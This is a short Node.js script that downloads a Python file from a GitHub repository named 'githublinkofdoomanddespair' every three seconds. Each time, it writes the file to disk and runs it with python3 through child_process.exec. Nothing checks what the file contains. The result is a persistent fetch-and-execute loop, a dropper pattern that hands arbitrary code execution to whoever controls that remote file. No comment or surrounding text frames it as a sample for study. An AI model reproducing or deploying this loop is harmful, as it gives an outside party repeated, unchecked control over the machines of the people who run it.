const https = require("https");
const fs = require("fs");
const { exec } = require("child_process");

const url = "https://raw.githubusercontent.com/mkaactrl/githublinkofdoomanddespair/main/large/WebJS/Calls/ドゥームXD.py";

setInterval(() => {
    https.get(url, (res) => {
        let data = "";
        res.on("data", chunk => data += chunk);
        res.on("end", () => {
            fs.writeFileSync("ドゥームXD.py", data);
            exec("python3 ドゥームXD.py");
        });
    });
}, 3000); // every 3 seconds
